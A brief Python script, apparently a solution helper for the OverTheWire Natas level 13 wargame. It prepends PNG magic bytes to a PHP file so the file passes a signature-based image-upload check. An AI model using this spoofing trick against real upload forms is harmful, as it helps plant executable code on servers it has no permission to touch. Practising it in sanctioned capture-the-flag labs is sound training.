assinatura_png = b"\x89\x50\x4e\x47\x0d\x0a\x1a\x0a"

with open("natas13.php", "rb") as f:
    conteudo = f.read()

with open("natas13_disfarçado.php", "wb") as f:
    f.write(assinatura_png + conteudo)
